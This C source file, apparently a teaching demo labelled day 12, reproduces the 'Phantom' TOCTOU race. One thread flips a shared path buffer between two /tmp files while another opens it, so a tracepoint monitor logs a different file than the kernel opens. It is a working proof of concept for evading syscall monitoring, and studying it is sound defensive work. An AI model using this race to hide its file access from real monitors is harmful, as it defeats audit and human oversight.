// TOCTOU demo (day 12; the Phantom attack, DEF CON 29): one thread opens buf in a loop while another flips buf
// between two same-length paths. The openat tracepoint copies buf before the kernel does, so it can
// log one file while the kernel opens the other.
#include <fcntl.h>
#include <pthread.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <stdlib.h>
static char buf[64] = "/tmp/benign";
static volatile int stop;
static void *flip(void *_) {
	while (!stop) {
		memcpy(buf, "/tmp/secret", 12);
		__asm__ volatile("" ::: "memory"); // or -O2 drops the first copy as a dead store
		memcpy(buf, "/tmp/benign", 12);
		__asm__ volatile("" ::: "memory");
	}
	return 0;
}
int main(int argc, char **argv) {
	int n = argc > 1 ? atoi(argv[1]) : 5000;
	close(open("/tmp/benign", O_CREAT | O_WRONLY, 0600));
	close(open("/tmp/secret", O_CREAT | O_WRONLY, 0600));
	pthread_t t; pthread_create(&t, 0, flip, 0);
	for (int i = 0; i < n; i++) { int fd = open(buf, O_RDONLY); if (fd >= 0) close(fd); }
	stop = 1; pthread_join(t, 0);
	return 0;
}
